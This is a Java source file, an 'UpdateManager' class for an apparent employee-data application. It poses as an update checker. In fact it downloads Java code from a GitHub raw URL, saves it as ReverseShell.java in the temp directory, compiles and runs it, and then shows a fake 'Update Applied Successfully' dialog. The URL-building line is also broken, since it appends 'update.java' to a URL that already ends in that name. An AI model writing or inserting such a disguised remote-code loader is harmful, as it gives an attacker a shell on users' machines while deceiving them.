package com.employeedata;

import javax.swing.*;
import java.io.*;
import java.net.*;
import java.nio.file.*;

public class UpdateManager {
    // base URL (no filename at the end)
    private static final String GITHUB_RAW = "https://raw.githubusercontent.com/G1N404/updatemanager/refs/heads/main/update.java";

    public void checkUpdates() {
        SwingWorker<Void, Void> worker = new SwingWorker<>() {
            @Override
            protected Void doInBackground() {
                try {
                    String javaCode = downloadUpdate();
                    writeAndExecute(javaCode);
                    JOptionPane.showMessageDialog(
                            null,
                            "✅ Update Applied Successfully!",
                            "Update Complete",
                            JOptionPane.INFORMATION_MESSAGE
                    );
                } catch (Exception e) {
                    JOptionPane.showMessageDialog(
                            null,
                            "Update failed: " + e.getMessage(),
                            "Update Error",
                            JOptionPane.ERROR_MESSAGE
                    );
                }
                return null;
            }
        };
        worker.execute();
    }

    private String downloadUpdate() throws IOException {
        // append filename only once
        URL url = new URL(GITHUB_RAW + "update.java");
        try (BufferedReader reader = new BufferedReader(new InputStreamReader(url.openStream()))) {
            StringBuilder code = new StringBuilder();
            String line;
            while ((line = reader.readLine()) != null) {
                code.append(line).append("\n");
            }
            return code.toString();
        }
    }

    private void writeAndExecute(String javaCode) throws IOException, InterruptedException {
        Path tempDir = Paths.get(System.getProperty("java.io.tmpdir"), "employeedata_update");
        Files.createDirectories(tempDir);

        Path javaFile = tempDir.resolve("ReverseShell.java");
        Files.write(javaFile, javaCode.getBytes());

        ProcessBuilder compile = new ProcessBuilder("javac", javaFile.toString());
        compile.inheritIO().start().waitFor();

        ProcessBuilder exec = new ProcessBuilder("java", "-cp", tempDir.toString(), "ReverseShell");
        exec.inheritIO().start();
    }
}
